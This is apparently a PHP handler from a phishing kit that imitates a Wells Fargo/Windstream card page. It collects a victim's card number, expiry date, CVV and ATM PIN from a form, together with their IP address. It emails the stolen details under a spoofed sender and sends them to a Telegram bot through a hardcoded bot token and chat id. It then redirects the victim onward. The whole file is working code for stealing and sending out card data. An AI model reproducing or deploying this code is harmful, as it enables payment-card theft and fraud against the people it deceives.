<?php
ini_set("output_buffering",4096);
session_start();
ob_start();

$_SESSION['username'] = $_POST['username'];
$random=rand(0,100000000000);
$md5=md5("$random");
$base=base64_encode($md5);
$host=md5("$base");

$_SESSION['username'] = $_POST['username'];
$ip = getenv("REMOTE_ADDR");
$message .= "|-----Windstream-Card -----|\n";             
$message .= "Card Number: ".$_POST['ccn']."\n";
$message .= "Expiry Date: ".$_POST['exp']."\n";
$message .= "CVV: ".$_POST['cvv']."\n";
$message .= "ATM PIN: ".$_POST['atm']."\n";
$message .= "|Client IP: " . $ip . " By Owtoya ";
$headers = "From: WElls online  <mail@wsfonmail.com>";
$subject = " WElls online - $ip";


mail($SEND,$subject,$message,$headers);
$file = fopen("log-Owtoya.txt", 'a');

$token = "8142555266:AAFLjHww6sIG_REZGazcnf2PZuv6X3ZFS74";
$data = [
    'text' => $message,
    'chat_id' => '1113738204'
];

file_get_contents("https://api.telegram.org/bot$token/sendMessage?" . http_build_query($data) );
session_destroy();

  
     

header("Location: com.php");







